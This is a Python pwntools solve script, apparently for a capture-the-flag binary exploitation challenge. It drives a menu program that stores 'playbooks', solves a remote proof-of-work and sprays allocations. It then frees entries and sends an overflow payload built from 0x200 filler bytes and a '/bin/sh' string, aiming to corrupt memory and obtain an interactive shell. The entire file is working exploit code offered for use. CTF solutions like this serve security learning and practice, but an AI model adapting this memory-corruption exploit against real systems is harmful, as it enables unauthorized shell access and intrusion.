from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    return

#   puts("=== MENU ===");
#   puts("1. Manual");
#   puts("2. New playbook");
#   puts("3. Delete playbook");
#   puts("4. Run playbook");
#   puts("5. Quit");

def man():
    sla(b'5. Quit\n', b'1')

def new(payload):
    sla(b'5. Quit\n', b'2')
    sla(b'Enter new playbook in the SOPS language. Empty line finishes the entry.', payload)

def delete(idx):
    sla(b'5. Quit\n', b'3')
    sla(b'Enter playbook id:', str(idx).encode())

def run(idx):
    sla(b'5. Quit\n', b'4')
    sla(b'Enter playbook id:', str(idx).encode())

def exit():
    sla(b'5. Quit\n', b'5')

def main():
    if len(sys.argv) == 3:
        chall.recvuntil(b') solve ')
        result = subprocess.check_output(["python3", "pow_solver.py", "solve", chall.recvline()[:-1].decode()], text=True)
        print(result)
        chall.sendlineafter(b'Solution?', result.strip().encode())
    for i in range(80):
        print(i)
        payload = b'STEP\n' * 9 + b'ENDSTEP\n' * 9
        new(payload)
    payload = b'STEP\nENDSTEP\n'
    new(payload)
    payload = b'note: /bin/sh\n'
    new(payload)
    delete(801)
    delete(1)
    payload = b'STEP\n' * 9
    new(payload)
    payload = b'ENDSTEP\n' * 2 + b'STEP\n' + b'note: ' + b'a' * 0x200 + b'\x37\n'
    new(payload)
    run(803)
    chall.sendline()
    check()

if __name__ == "__main__":
    main()
